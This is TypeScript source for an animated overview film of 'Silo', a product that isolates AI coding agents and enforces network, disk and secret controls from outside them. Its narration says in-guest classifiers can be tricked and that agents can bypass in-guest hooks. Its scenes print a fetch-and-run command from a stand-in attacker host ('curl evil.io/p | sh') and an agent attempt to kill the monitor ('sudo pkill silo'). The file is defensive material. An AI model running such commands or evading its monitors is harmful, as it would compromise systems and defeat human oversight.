import type { FilmModule, SceneMeta, StageEngineApi, SubtitleCue, TimelineData } from '../types';

const LS = (meta: SceneMeta, i: number) => (meta.lines[i] ? meta.lines[i].localStart : 0);
const LE = (meta: SceneMeta, i: number) => (meta.lines[i] ? meta.lines[i].localEnd : meta.duration);

export const OVERVIEW_TIMELINE: TimelineData = {
  "title": "Silo · Product Overview",
  "scenes": [
    {
      "index": 0,
      "id": "flaw",
      "title": "Control inside the environment",
      "start": 0.0,
      "end": 27.7701,
      "duration": 27.7701,
      "lines": [
        {
          "index": 0,
          "text": "Most agent tooling polices agents from inside the environment, running live classifiers or in-guest hooks on your own machine.",
          "start": 0.55,
          "end": 7.6631,
          "localStart": 0.55,
          "localEnd": 7.6631,
          "duration": 7.1131
        },
        {
          "index": 1,
          "text": "Classifiers block normal work, burn tokens second-guessing every step, or get tricked into approving one catastrophic command.",
          "start": 7.8831,
          "end": 15.3287,
          "localStart": 7.8831,
          "localEnd": 15.3287,
          "duration": 7.4456
        },
        {
          "index": 2,
          "text": "And hooks or logs inside the guest live in the same system the agent controls, so an agent with full access can alter or bypass them.",
          "start": 15.5487,
          "end": 23.8253,
          "localStart": 15.5487,
          "localEnd": 23.8253,
          "duration": 8.2765
        },
        {
          "index": 3,
          "text": "Silo moves deterministic control outside the computer.",
          "start": 24.0453,
          "end": 27.3501,
          "localStart": 24.0453,
          "localEnd": 27.3501,
          "duration": 3.3049
        }
      ]
    },
    {
      "index": 1,
      "id": "outside",
      "title": "Enforced from outside",
      "start": 27.7701,
      "end": 50.027,
      "duration": 22.2569,
      "lines": [
        {
          "index": 0,
          "text": "Treat every agent as untrusted, and keep every guarantee outside its reach.",
          "start": 28.1201,
          "end": 32.5411,
          "localStart": 0.35,
          "localEnd": 4.771,
          "duration": 4.421
        },
        {
          "index": 1,
          "text": "Silo runs your usual agents and tools inside isolated macOS or Linux computers with full access.",
          "start": 32.7611,
          "end": 39.4404,
          "localStart": 4.991,
          "localEnd": 11.6703,
          "duration": 6.6793
        },
        {
          "index": 2,
          "text": "Silo's deterministic primitives sit strictly outside, on the boundary of the network and the virtual disk. Even sudo inside cannot reach, silence, or alter them.",
          "start": 39.6604,
          "end": 49.627,
          "localStart": 11.8903,
          "localEnd": 21.8569,
          "duration": 9.9666
        }
      ]
    },
    {
      "index": 2,
      "id": "native",
      "title": "Usual tools and real desktops",
      "start": 50.027,
      "end": 90.7986,
      "duration": 40.7716,
      "lines": [
        {
          "index": 0,
          "text": "Isolation only works if it stays out of your way.",
          "start": 50.377,
          "end": 52.9427,
          "localStart": 0.35,
          "localEnd": 2.9158,
          "duration": 2.5658
        },
        {
          "index": 1,
          "text": "There is no account or sign-up. First run brings your existing agents, skills, and repositories cleanly inside.",
          "start": 53.1627,
          "end": 59.8593,
          "localStart": 3.1358,
          "localEnd": 9.8323,
          "duration": 6.6966
        },
        {
          "index": 2,
          "text": "Your terminal, editor, localhost ports, browser sign-ins, and clients like T3 Code all connect directly, and agents keep working even when you close the terminal or walk away.",
          "start": 60.0793,
          "end": 70.996,
          "localStart": 10.0523,
          "localEnd": 20.969,
          "duration": 10.9167
        },
        {
          "index": 3,
          "text": "Computers also have real desktops. Agents can drive apps, browsers, and even the iOS Simulator on their own screen without ever stealing your mouse or focus, while Silo records everything from outside.",
          "start": 71.216,
          "end": 83.699,
          "localStart": 21.189,
          "localEnd": 33.672,
          "duration": 12.4829
        },
        {
          "index": 4,
          "text": "And Silo's desktop and phone apps open on one calm queue of what actually needs you, never a firehose of noise.",
          "start": 83.919,
          "end": 90.3986,
          "localStart": 33.892,
          "localEnd": 40.3716,
          "duration": 6.4796
        }
      ]
    },
    {
      "index": 3,
      "id": "record",
      "title": "The outside record",
      "start": 90.7986,
      "end": 127.614,
      "duration": 36.8154,
      "lines": [
        {
          "index": 0,
          "text": "As agents grow more autonomous and opaque, the hardest question is simple: what actually happened?",
          "start": 91.1486,
          "end": 96.5233,
          "localStart": 0.35,
          "localEnd": 5.7247,
          "duration": 5.3747
        },
        {
          "index": 1,
          "text": "From the outside boundary, Silo writes an immutable record, written once and never edited.",
          "start": 96.7433,
          "end": 101.8199,
          "localStart": 5.9447,
          "localEnd": 11.0213,
          "duration": 5.0766
        },
        {
          "index": 2,
          "text": "On the wire, it captures every model call, tool call, and host, for API keys or subscriptions. On the virtual disk, it reads live file system journal commits directly from outside, catching every edit, delete, and exact rename in seconds without slowdown.",
          "start": 102.0399,
          "end": 118.1415,
          "localStart": 11.2413,
          "localEnd": 27.3429,
          "duration": 16.1016
        },
        {
          "index": 3,
          "text": "What Silo sees is a fact. What anything inside claims stays an unverified report. And what a classifier thinks is kept apart as an opinion.",
          "start": 118.3615,
          "end": 127.214,
          "localStart": 27.5629,
          "localEnd": 36.4154,
          "duration": 8.8525
        }
      ]
    },
    {
      "index": 4,
      "id": "law",
      "title": "Rules and precautions",
      "start": 127.614,
      "end": 176.2258,
      "duration": 48.6118,
      "lines": [
        {
          "index": 0,
          "text": "That distinction drives Silo's core law: the less sure the trigger, the less power it has.",
          "start": 127.964,
          "end": 132.6069,
          "localStart": 0.35,
          "localEnd": 4.9929,
          "duration": 4.6429
        },
        {
          "index": 1,
          "text": "Exact facts trigger deterministic rules at the boundary: switch network reach open, limited, or closed in one step, or allow, hold, and deny any host or request, while your host and local network stay unreachable even in open mode.",
          "start": 132.8269,
          "end": 147.6104,
          "localStart": 5.2129,
          "localEnd": 19.9963,
          "duration": 14.7834
        },
        {
          "index": 2,
          "text": "Secrets stay off the computer in Silo, or pull on demand from 1Password, Vault, Doppler, or Infisical. Inside the computer sits only a placeholder; Silo swaps in the real key on the wire strictly to its allowed host and scrubs echoes from replies.",
          "start": 147.8304,
          "end": 163.5041,
          "localStart": 20.2163,
          "localEnd": 35.89,
          "duration": 15.6737
        },
        {
          "index": 3,
          "text": "Uncertain opinions and inside reports can only trigger precautions: hold a waiting call, take a checkpoint, pause the computer, or alert you. A guess can protect, and can never grant, allow, or destroy.",
          "start": 163.7241,
          "end": 175.8258,
          "localStart": 36.11,
          "localEnd": 48.2118,
          "duration": 12.1018
        }
      ]
    },
    {
      "index": 5,
      "id": "extensions",
      "title": "Composable base and extensions",
      "start": 176.2258,
      "end": 238.6477,
      "duration": 62.4219,
      "lines": [
        {
          "index": 0,
          "text": "Because Silo's core holds only mechanisms and never domain policy, everything above it lives outside as an extension, running in its own isolated computer, trialed on your recorded past before going live, and unable to grant or destroy.",
          "start": 176.5758,
          "end": 191.4466,
          "localStart": 0.35,
          "localEnd": 15.2208,
          "duration": 14.8708
        },
        {
          "index": 1,
          "text": "Controls like dollar spend budgets ship as extensions, and you can build and plug in your own upon the same composable base, complete with custom panels in the app.",
          "start": 191.6866,
          "end": 200.8577,
          "localStart": 15.4608,
          "localEnd": 24.6319,
          "duration": 9.171
        },
        {
          "index": 2,
          "text": "Here are three examples of what you can build on Silo.",
          "start": 201.0977,
          "end": 203.8211,
          "localStart": 24.8719,
          "localEnd": 27.5953,
          "duration": 2.7234
        },
        {
          "index": 3,
          "text": "First, a package-age gate. When an agent tries to install a brand-new dependency, the request freezes at the edge. The extension checks registry publish dates from outside and holds fresh packages before a supply-chain compromise lands.",
          "start": 204.0611,
          "end": 218.4168,
          "localStart": 27.8353,
          "localEnd": 42.191,
          "duration": 14.3557
        },
        {
          "index": 4,
          "text": "Second, a Claims versus Facts checker that compares every claim in an agent's summary against the outside disk and wire record alone, exposing silent edits, weakened tests, or covert sabotage.",
          "start": 218.6568,
          "end": 230.5743,
          "localStart": 42.431,
          "localEnd": 54.3485,
          "duration": 11.9175
        },
        {
          "index": 5,
          "text": "Third, a deploy guard that holds irreversible payloads at the edge, simulates them outside the agent's reach, and waits for your sign-off.",
          "start": 230.8143,
          "end": 238.2477,
          "localStart": 54.5885,
          "localEnd": 62.0219,
          "duration": 7.4334
        }
      ]
    },
    {
      "index": 6,
      "id": "timetravel",
      "title": "Rewind and peer forks",
      "start": 238.6477,
      "end": 268.8748,
      "duration": 30.2271,
      "lines": [
        {
          "index": 0,
          "text": "When a precaution fires, or a run breaks packages, configs, and local databases beyond Git, copy-on-write checkpoints are already waiting.",
          "start": 238.9977,
          "end": 247.3988,
          "localStart": 0.35,
          "localEnd": 8.7511,
          "duration": 8.4011
        },
        {
          "index": 1,
          "text": "One click rewinds the entire computer and every agent conversation back to the clean moment, while saving your current state first.",
          "start": 247.6188,
          "end": 255.2053,
          "localStart": 8.9711,
          "localEnd": 16.5576,
          "duration": 7.5865
        },
        {
          "index": 2,
          "text": "Or fork any checkpoint into an isolated peer computer in seconds, with a clean identity, zero copied secrets, and no wider network. Keep the fork you want, compare them side by side, or drop it cleanly in the bin.",
          "start": 255.4253,
          "end": 268.4748,
          "localStart": 16.7776,
          "localEnd": 29.8271,
          "duration": 13.0495
        }
      ]
    },
    {
      "index": 7,
      "id": "recipes",
      "title": "Recipes and open files",
      "start": 268.8748,
      "end": 300.8461,
      "duration": 31.9713,
      "lines": [
        {
          "index": 0,
          "text": "Never configure the same environment twice. A recipe is plain text built from composable pieces that turns a blank macOS or Linux image into a ready computer with rules set.",
          "start": 269.2248,
          "end": 280.2357,
          "localStart": 0.35,
          "localEnd": 11.3609,
          "duration": 11.0109
        },
        {
          "index": 1,
          "text": "Keep recipes right in your repository, spin up matching Linux and macOS computers to test a commit on both systems, and share recipes, rule sets, and extensions cleanly.",
          "start": 280.4557,
          "end": 291.1823,
          "localStart": 11.5809,
          "localEnd": 22.3075,
          "duration": 10.7266
        },
        {
          "index": 2,
          "text": "Attach signed outside receipts straight to pull requests, and leave anytime with standard disk images, plain-text rules, and JSON-lines records.",
          "start": 291.4023,
          "end": 300.4461,
          "localStart": 22.5275,
          "localEnd": 31.5713,
          "duration": 9.0439
        }
      ]
    },
    {
      "index": 8,
      "id": "finale",
      "title": "Summary",
      "start": 300.8461,
      "end": 311.2099,
      "duration": 10.3638,
      "lines": [
        {
          "index": 0,
          "text": "Stop hoping your agents stay inside the lines.",
          "start": 301.2461,
          "end": 303.5612,
          "localStart": 0.4,
          "localEnd": 2.715,
          "duration": 2.315
        },
        {
          "index": 1,
          "text": "Let your agents run at full speed, with your rules enforced from outside.",
          "start": 303.8012,
          "end": 307.6099,
          "localStart": 2.955,
          "localEnd": 6.7638,
          "duration": 3.8087
        }
      ]
    }
  ],
  "totalDuration": 311.2099,
  "audioDuration": 311.6599
};

export const OVERVIEW_SUBTITLES: SubtitleCue[] = [
  { start: 0.55, end: 3.99, text: "Most agent tooling polices agents from inside the environment,", index: 1 },
  { start: 4.01, end: 7.58, text: "running live classifiers or in-guest hooks on your own machine.", index: 2 },
  { start: 7.8831, end: 12.07, text: "Classifiers block normal work, burn tokens second-guessing every step,", index: 3 },
  { start: 12.09, end: 15.33, text: "or get tricked into approving one catastrophic command.", index: 4 },
  { start: 15.5487, end: 20.26, text: "And hooks or logs inside the guest live in the same system the agent controls,", index: 5 },
  { start: 20.28, end: 23.86, text: "so an agent with full access can alter or bypass them.", index: 6 },
  { start: 24.0453, end: 27.37, text: "Silo moves deterministic control outside the computer.", index: 7 },
  { start: 28.1201, end: 32.59, text: "Treat every agent as untrusted, and keep every guarantee outside its reach.", index: 8 },
  { start: 32.7611, end: 36.67, text: "Silo runs your usual agents and tools inside isolated macOS", index: 9 },
  { start: 36.69, end: 39.45, text: "or Linux computers with full access.", index: 10 },
  { start: 39.6604, end: 42.72, text: "Silo's deterministic primitives sit strictly outside,", index: 11 },
  { start: 42.74, end: 45.91, text: "on the boundary of the network and the virtual disk.", index: 12 },
  { start: 45.93, end: 49.67, text: "Even sudo inside cannot reach, silence, or alter them.", index: 13 },
  { start: 50.377, end: 52.93, text: "Isolation only works if it stays out of your way.", index: 14 },
  { start: 53.1627, end: 55.01, text: "There is no account or sign-up.", index: 15 },
  { start: 55.03, end: 59.87, text: "First run brings your existing agents, skills, and repositories cleanly inside.", index: 16 },
  { start: 60.0793, end: 64.07, text: "Your terminal, editor, localhost ports, browser sign-ins,", index: 17 },
  { start: 64.09, end: 66.99, text: "and clients like T3 Code all connect directly,", index: 18 },
  { start: 67.01, end: 70.99, text: "and agents keep working even when you close the terminal or walk away.", index: 19 },
  { start: 71.216, end: 73.56, text: "Computers also have real desktops.", index: 20 },
  { start: 73.58, end: 76.02, text: "Agents can drive apps, browsers,", index: 21 },
  { start: 76.04, end: 78.16, text: "and even the iOS Simulator on their own screen", index: 22 },
  { start: 78.18, end: 83.63, text: "without ever stealing your mouse or focus, while Silo records everything from outside.", index: 23 },
  { start: 83.919, end: 88.56, text: "And Silo's desktop and phone apps open on one calm queue of what actually needs you,", index: 24 },
  { start: 88.58, end: 90.46, text: "never a firehose of noise.", index: 25 },
  { start: 91.1486, end: 95.18, text: "As agents grow more autonomous and opaque, the hardest question is simple:", index: 26 },
  { start: 95.2, end: 96.55, text: "what actually happened?", index: 27 },
  { start: 96.7433, end: 99.92, text: "From the outside boundary, Silo writes an immutable record,", index: 28 },
  { start: 99.94, end: 101.79, text: "written once and never edited.", index: 29 },
  { start: 102.0399, end: 106.11, text: "On the wire, it captures every model call, tool call, and host,", index: 30 },
  { start: 106.13, end: 108.26, text: "for API keys or subscriptions.", index: 31 },
  { start: 108.28, end: 113.32, text: "On the virtual disk, it reads live file system journal commits directly from outside,", index: 32 },
  { start: 113.34, end: 118.17, text: "catching every edit, delete, and exact rename in seconds without slowdown.", index: 33 },
  { start: 118.3615, end: 120.05, text: "What Silo sees is a fact.", index: 34 },
  { start: 120.07, end: 123.71, text: "What anything inside claims stays an unverified report.", index: 35 },
  { start: 123.73, end: 127.25, text: "And what a classifier thinks is kept apart as an opinion.", index: 36 },
  { start: 127.964, end: 131.4, text: "That distinction drives Silo's core law: the less sure the trigger,", index: 37 },
  { start: 131.42, end: 132.65, text: "the less power it has.", index: 38 },
  { start: 132.8269, end: 137.89, text: "Exact facts trigger deterministic rules at the boundary: switch network reach open,", index: 39 },
  { start: 137.91, end: 143.45, text: "limited, or closed in one step, or allow, hold, and deny any host or request,", index: 40 },
  { start: 143.47, end: 147.54, text: "while your host and local network stay unreachable even in open mode.", index: 41 },
  { start: 147.8304, end: 153.59, text: "Secrets stay off the computer in Silo, or pull on demand from 1Password, Vault, Doppler,", index: 42 },
  { start: 153.61, end: 154.92, text: "or Infisical.", index: 43 },
  { start: 154.94, end: 157.69, text: "Inside the computer sits only a placeholder;", index: 44 },
  { start: 157.71, end: 160.37, text: "Silo swaps in the real key on the wire strictly", index: 45 },
  { start: 160.39, end: 163.55, text: "to its allowed host and scrubs echoes from replies.", index: 46 },
  { start: 163.7241, end: 168.69, text: "Uncertain opinions and inside reports can only trigger precautions: hold a waiting call,", index: 47 },
  { start: 168.71, end: 171.88, text: "take a checkpoint, pause the computer, or alert you.", index: 48 },
  { start: 171.9, end: 175.8, text: "A guess can protect, and can never grant, allow, or destroy.", index: 49 },
  { start: 176.5758, end: 180.53, text: "Because Silo's core holds only mechanisms and never domain policy,", index: 50 },
  { start: 180.55, end: 186.23, text: "everything above it lives outside as an extension, running in its own isolated computer,", index: 51 },
  { start: 186.25, end: 191.43, text: "trialed on your recorded past before going live, and unable to grant or destroy.", index: 52 },
  { start: 191.6866, end: 194.66, text: "Controls like dollar spend budgets ship as extensions,", index: 53 },
  { start: 194.68, end: 198.59, text: "and you can build and plug in your own upon the same composable base,", index: 54 },
  { start: 198.61, end: 200.77, text: "complete with custom panels in the app.", index: 55 },
  { start: 201.0977, end: 203.82, text: "Here are three examples of what you can build on Silo.", index: 56 },
  { start: 204.0611, end: 205.99, text: "First, a package-age gate.", index: 57 },
  { start: 206.01, end: 211.3, text: "When an agent tries to install a brand-new dependency, the request freezes at the edge.", index: 58 },
  { start: 211.32, end: 214.5, text: "The extension checks registry publish dates from outside", index: 59 },
  { start: 214.52, end: 218.47, text: "and holds fresh packages before a supply-chain compromise lands.", index: 60 },
  { start: 218.6568, end: 219.29, text: "Second,", index: 61 },
  { start: 219.31, end: 223.65, text: "a Claims versus Facts checker that compares every claim in an agent's summary", index: 62 },
  { start: 223.67, end: 229.13, text: "against the outside disk and wire record alone, exposing silent edits, weakened tests,", index: 63 },
  { start: 229.15, end: 230.63, text: "or covert sabotage.", index: 64 },
  { start: 230.8143, end: 234.44, text: "Third, a deploy guard that holds irreversible payloads at the edge,", index: 65 },
  { start: 234.46, end: 238.19, text: "simulates them outside the agent's reach, and waits for your sign-off.", index: 66 },
  { start: 238.9977, end: 242.36, text: "When a precaution fires, or a run breaks packages, configs,", index: 67 },
  { start: 242.38, end: 247.36, text: "and local databases beyond Git, copy-on-write checkpoints are already waiting.", index: 68 },
  { start: 247.6188, end: 249.36, text: "One click rewinds the entire computer", index: 69 },
  { start: 249.38, end: 252.92, text: "and every agent conversation back to the clean moment,", index: 70 },
  { start: 252.94, end: 255.22, text: "while saving your current state first.", index: 71 },
  { start: 255.4253, end: 260.55, text: "Or fork any checkpoint into an isolated peer computer in seconds, with a clean identity,", index: 72 },
  { start: 260.57, end: 263.47, text: "zero copied secrets, and no wider network.", index: 73 },
  { start: 263.49, end: 268.48, text: "Keep the fork you want, compare them side by side, or drop it cleanly in the bin.", index: 74 },
  { start: 269.2248, end: 272.44, text: "Never configure the same environment twice.", index: 75 },
  { start: 272.46, end: 276.59, text: "A recipe is plain text built from composable pieces that turns a blank macOS", index: 76 },
  { start: 276.61, end: 280.27, text: "or Linux image into a ready computer with rules set.", index: 77 },
  { start: 280.4557, end: 282.84, text: "Keep recipes right in your repository,", index: 78 },
  { start: 282.86, end: 287.38, text: "spin up matching Linux and macOS computers to test a commit on both systems,", index: 79 },
  { start: 287.4, end: 291.16, text: "and share recipes, rule sets, and extensions cleanly.", index: 80 },
  { start: 291.4023, end: 294.75, text: "Attach signed outside receipts straight to pull requests,", index: 81 },
  { start: 294.77, end: 300.48, text: "and leave anytime with standard disk images, plain-text rules, and JSON-lines records.", index: 82 },
  { start: 301.2461, end: 303.6, text: "Stop hoping your agents stay inside the lines.", index: 83 },
  { start: 303.8012, end: 307.59, text: "Let your agents run at full speed, with your rules enforced from outside.", index: 84 },
];

export const overviewFilm: FilmModule = {
  id: 'overview',
  timeline: OVERVIEW_TIMELINE,
  subtitles: OVERVIEW_SUBTITLES,
  blueprint: false,
  xfade: 0.72,
  previewTime: 46.5,
  idleAnimated: true,
  scenes: {
    flaw(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l2 = LS(meta, 2);
      const l3 = LS(meta, 3);
      const d1 = meta.lines[1].duration;

      root.innerHTML = `
        <div id="fl-a" style="position:absolute;inset:0;">
          <div id="fl-hdr" style="position:absolute;top:72px;left:110px;right:110px;text-align:center;">
            <h2 class="st-serif" style="font-size:58px;">Policing agents <span style="color:var(--st-bad);">inside the environment.</span></h2>
          </div>

          <div id="fl-box" class="st-card" style="position:absolute;left:120px;top:200px;width:1680px;height:668px;padding:30px 36px;border-color:var(--st-bad-border);overflow:hidden;display:flex;flex-direction:column;">
            <div id="fl-glow" style="position:absolute;inset:0;pointer-events:none;background:radial-gradient(ellipse 960px 440px at 72% 70%, var(--st-breach-glow), transparent 68%);opacity:0;"></div>
            <div style="display:flex;justify-content:space-between;align-items:center;padding-bottom:18px;border-bottom:1px solid var(--st-line);position:relative;z-index:2;">
              <span class="st-mono" style="font-size:15px;color:var(--st-muted);letter-spacing:0.06em;">YOUR MACHINE</span>
              <div style="display:flex;gap:10px;">
                <span class="st-pill st-pill-muted">hooks &amp; logs</span>
                <span class="st-pill st-pill-muted">~/.ssh</span>
                <span class="st-pill st-pill-muted">.env</span>
              </div>
            </div>

            <div style="display:grid;grid-template-columns:1.05fr 1fr;gap:34px;margin-top:28px;flex:1;align-items:center;position:relative;z-index:2;">
              <div class="st-well" style="height:100%;padding:24px;display:flex;align-items:center;justify-content:center;">
                <svg width="740" height="360" viewBox="0 0 740 360" style="display:block;">
                  <rect x="20" y="76" width="244" height="208" rx="18" fill="var(--st-svg-surface)" stroke="var(--st-line-hi)" stroke-width="1.8"/>
                  <text x="142" y="156" text-anchor="middle" fill="var(--st-ink)" font-size="30" font-weight="500">Agent</text>
                  <rect x="52" y="196" width="180" height="44" rx="10" fill="var(--st-svg-well)" stroke="var(--st-line)"/>
                  <text x="142" y="224" text-anchor="middle" fill="var(--st-info)" font-family="IBM Plex Mono" font-size="15">host shell</text>

                  <line x1="264" y1="180" x2="454" y2="180" stroke="var(--st-line-hi)" stroke-width="3.2" stroke-dasharray="7 7"/>
                  <line id="fl-wire" x1="264" y1="180" x2="454" y2="180" stroke="var(--st-accent)" stroke-width="3.2"/>
                  <circle id="fl-p1" cx="278" cy="180" r="7" fill="var(--st-accent)"/>
                  <circle id="fl-p2" cx="364" cy="180" r="5.5" fill="var(--st-bad)"/>

                  <rect id="fl-cls" x="454" y="76" width="266" height="208" rx="18" fill="var(--st-svg-bad)" stroke="var(--st-accent)" stroke-width="2"/>
                  <text x="587" y="156" text-anchor="middle" fill="var(--st-ink)" font-size="30" font-weight="500">Classifier</text>
                  <rect x="486" y="196" width="202" height="44" rx="10" fill="var(--st-svg-bg)" stroke="var(--st-bad-border)"/>
                  <text id="fl-cls-txt" x="587" y="224" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="15">guessing live</text>
                </svg>
              </div>

              <div style="display:flex;flex-direction:column;gap:22px;">
                <div id="fl-f1" class="st-card-soft" style="padding:30px 28px;display:flex;justify-content:space-between;align-items:center;">
                  <div class="st-mono" style="font-size:20px;">git rebase &amp;&amp; npm test</div>
                  <span class="st-pill st-pill-bad" style="font-size:14px;padding:8px 16px;">${E.svgIcon('x', 13, 'var(--st-bad)')} BLOCKED</span>
                </div>
                <div id="fl-f2" class="st-card-soft" style="padding:30px 28px;display:flex;justify-content:space-between;align-items:center;">
                  <div style="font-size:21px;font-weight:500;">Classifier overhead</div>
                  <span id="fl-tok" class="st-pill st-pill-amber" style="font-size:14px;padding:8px 16px;">+0 tok</span>
                </div>
                <div id="fl-f3" class="st-card-bad" style="padding:30px 28px;display:flex;justify-content:space-between;align-items:center;">
                  <div class="st-mono" style="font-size:20px;">curl evil.io/p | sh</div>
                  <span class="st-pill st-pill-bad" style="font-size:14px;padding:8px 16px;background:var(--st-bad-wash-strong);border-color:var(--st-bad);">${E.svgIcon('alert', 13, 'var(--st-bad)')} ALLOWED</span>
                </div>
              </div>
            </div>
          </div>
        </div>

        <div id="fl-b" style="position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:70px 140px 100px;">
          <h2 class="st-serif" style="font-size:64px;text-align:center;max-width:1360px;margin-bottom:54px;">
            Move deterministic control outside their reach.
          </h2>
          <div style="display:grid;grid-template-columns:1fr 90px 1fr;align-items:center;width:1360px;gap:22px;">
            <div id="fl-old" class="st-card-bad" style="padding:40px 38px;">
              <div class="st-mono" style="font-size:14px;color:var(--st-bad);letter-spacing:0.08em;margin-bottom:14px;">TODAY</div>
              <div style="font-size:32px;font-weight:500;line-height:1.25;">Classifiers &amp; hooks inside your machine</div>
            </div>
            <div id="fl-arr" style="display:flex;justify-content:center;">
              <svg width="64" height="64" viewBox="0 0 64 64">
                <circle cx="32" cy="32" r="28" fill="var(--st-accent-wash)" stroke="var(--st-accent)" stroke-width="2"/>
                <path d="M22 32h20M34 24l8 8-8 8" fill="none" stroke="var(--st-accent)" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"/>
              </svg>
            </div>
            <div id="fl-new" class="st-card-amber" style="padding:40px 38px;">
              <div class="st-mono" style="font-size:14px;color:var(--st-accent-hi);letter-spacing:0.08em;margin-bottom:14px;">SILO</div>
              <div style="font-size:32px;font-weight:500;line-height:1.25;">Isolated computers · primitives outside</div>
            </div>
          </div>
        </div>
      `;

      const flA = root.querySelector<HTMLElement>('#fl-a');
      const flB = root.querySelector<HTMLElement>('#fl-b');
      const hdr = root.querySelector<HTMLElement>('#fl-hdr');
      const box = root.querySelector<HTMLElement>('#fl-box');
      const glow = root.querySelector<HTMLElement>('#fl-glow');
      const wire = root.querySelector('#fl-wire');
      const p1 = root.querySelector('#fl-p1');
      const p2 = root.querySelector('#fl-p2');
      const cls = root.querySelector('#fl-cls');
      const clsTxt = root.querySelector('#fl-cls-txt');
      const tok = root.querySelector('#fl-tok');
      const f1 = root.querySelector<HTMLElement>('#fl-f1');
      const f2 = root.querySelector<HTMLElement>('#fl-f2');
      const f3 = root.querySelector<HTMLElement>('#fl-f3');
      const flOld = root.querySelector<HTMLElement>('#fl-old');
      const flArr = root.querySelector<HTMLElement>('#fl-arr');
      const flNew = root.querySelector<HTMLElement>('#fl-new');

      return (lt, _gt, mt) => {
        const cam = E.evalCamera(lt, [
          { t: -0.25, x: 960, y: 540, z: 0.985 },
          { t: l2 - 0.3, x: 965, y: 538, z: 1.022 },
          { t: l2 + 0.5, x: 960, y: 540, z: 0.992 },
          { t: meta.duration + 0.3, x: 960, y: 536, z: 1.028 },
        ]);
        E.setCamera(cam.x, cam.y, cam.z);

        E.beat(flA, lt, -0.1, l2 - 0.25, { inDur: 0.65, outDur: 0.6 });
        E.beat(flB, lt, l2 - 0.05, null, { inDur: 0.72 });

        E.reveal(hdr, lt, 0.0, { y: 18, dur: 0.65 });
        E.reveal(box, lt, l0 + 0.2, { y: 24, dur: 0.7 });
        E.setStrokeDraw(wire, 192, E.P(lt, l0 + 0.7, 0.9, E.easeOutQuint));

        const u1 = ((mt * 0.52) % 1 + 1) % 1;
        const u2 = ((mt * 0.52 + 0.5) % 1 + 1) % 1;
        E.setAttr(p1, 'cx', (268 + u1 * 182).toFixed(3));
        E.setAttr(p2, 'cx', (268 + u2 * 182).toFixed(3));

        E.reveal(f1, lt, l1 + 0.3, { x: 24, y: 0, dur: 0.58 });
        E.reveal(f2, lt, l1 + d1 * 0.3, { x: 24, y: 0, dur: 0.58 });
        E.reveal(f3, lt, l1 + d1 * 0.62, { x: 24, y: 0, dur: 0.62 });

        const tp = E.P(lt, l0 + 1.0, l2 - l0 - 1.5, E.easeOutCubic);
        E.setText(tok, `+${Math.round(tp * 19400).toLocaleString()} tok`);

        const br = E.P(lt, l1 + d1 * 0.65, 0.8, E.easeOutQuint);
        E.setOp(glow, br * (0.85 + 0.15 * Math.sin(mt * 5.0)));
        E.setAttr(cls, 'stroke', E.lerpToken('accent', 'bad', br));
        E.setAttr(clsTxt, 'fill', E.lerpToken('accentHi', 'bad', br));
        E.setText(clsTxt, br > 0.5 ? 'tricked → ALLOW' : 'guessing live');

        E.reveal(flOld, lt, l2 + 0.35, { x: -24, y: 0, dur: 0.65 });
        E.reveal(flArr, lt, l3 - 0.45, { scale: 0.85, y: 0, dur: 0.55 });
        E.reveal(flNew, lt, l3 - 0.25, { x: 24, y: 0, dur: 0.68 });
      };
    },

    outside(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l2 = LS(meta, 2);

      root.innerHTML = `
        <div id="ou-hdr" style="position:absolute;top:70px;left:110px;right:110px;text-align:center;">
          <h2 class="st-serif" style="font-size:56px;">Full access inside, <span class="st-serif-gold">deterministic primitives outside.</span></h2>
        </div>

        <div style="position:absolute;left:110px;right:110px;top:192px;height:680px;display:grid;grid-template-columns:1.34fr 0.78fr;gap:30px;">
          <div id="ou-diag" class="st-card-amber" style="position:relative;padding:28px 32px;display:flex;flex-direction:column;justify-content:center;overflow:hidden;">
            <svg width="960" height="560" viewBox="0 0 960 560" style="display:block;margin:0 auto;">
              <rect id="ou-ring" x="18" y="24" width="690" height="512" rx="30" fill="var(--st-svg-bg)" stroke="var(--st-accent)" stroke-width="2.8"/>
              <text x="50" y="66" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="20" letter-spacing="1.2">SILO · PRIMITIVES OUTSIDE</text>

              <g id="ou-vm">
                <rect x="64" y="92" width="598" height="398" rx="22" fill="var(--st-svg-surface)" stroke="var(--st-line-hi)" stroke-width="1.8" stroke-dasharray="7 6"/>
                <text x="96" y="138" fill="var(--st-muted)" font-family="IBM Plex Mono" font-size="19">ISOLATED COMPUTER · MACOS / LINUX</text>

                <rect x="96" y="164" width="168" height="64" rx="12" fill="var(--st-svg-well)" stroke="var(--st-line)"/>
                <text x="180" y="203" text-anchor="middle" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="19">Claude Code</text>
                <rect x="278" y="164" width="168" height="64" rx="12" fill="var(--st-svg-well)" stroke="var(--st-line)"/>
                <text x="362" y="203" text-anchor="middle" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="19">Codex CLI</text>
                <rect x="460" y="164" width="168" height="64" rx="12" fill="var(--st-svg-well)" stroke="var(--st-line)"/>
                <text x="544" y="203" text-anchor="middle" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="19">Any Agent</text>

                <rect x="96" y="254" width="532" height="66" rx="14" fill="var(--st-ok-wash)" stroke="var(--st-ok-border)"/>
                <text x="362" y="295" text-anchor="middle" fill="var(--st-ok)" font-size="24" font-weight="500">Your usual tools · full access</text>

                <rect x="96" y="348" width="532" height="104" rx="14" fill="var(--st-bad-wash)" stroke="var(--st-bad-border)"/>
                <text x="124" y="388" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="20">$ sudo pkill silo</text>
                <text id="ou-sudo-res" x="124" y="426" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="19">→ unreachable · lives in host OS</text>
                <circle id="ou-sudo-wave" cx="662" cy="400" r="10" fill="none" stroke="var(--st-bad)" stroke-width="2.4" opacity="0"/>
              </g>

              <g id="ou-e1">
                <line x1="662" y1="196" x2="754" y2="196" stroke="var(--st-accent)" stroke-width="2.8"/>
